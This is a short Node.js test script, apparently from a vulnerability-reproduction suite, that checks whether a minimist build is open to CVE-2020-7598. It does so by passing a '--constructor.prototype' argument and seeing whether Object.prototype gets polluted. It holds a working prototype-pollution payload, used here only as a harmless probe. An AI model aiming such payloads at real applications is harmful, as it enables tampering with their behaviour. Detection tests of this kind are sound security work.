// CVE-2020-7598 payload: a dotted key that walks constructor -> prototype -> property.
// Triggered = Object.prototype gained a property from attacker-controlled argv.
const path = require("path");
const root = process.env.ATHAR_TARGET;
const minimist = require(path.join(root, "index.js"));

delete Object.prototype.atharPolluted;
minimist(["--constructor.prototype.atharPolluted=yes"]);
const triggered = {}.atharPolluted === "yes";
delete Object.prototype.atharPolluted;

process.stdout.write(JSON.stringify({
  triggered,
  detail: triggered
    ? "argv key constructor.prototype reached Object.prototype"
    : "argv key constructor.prototype was rejected",
}) + "\n");
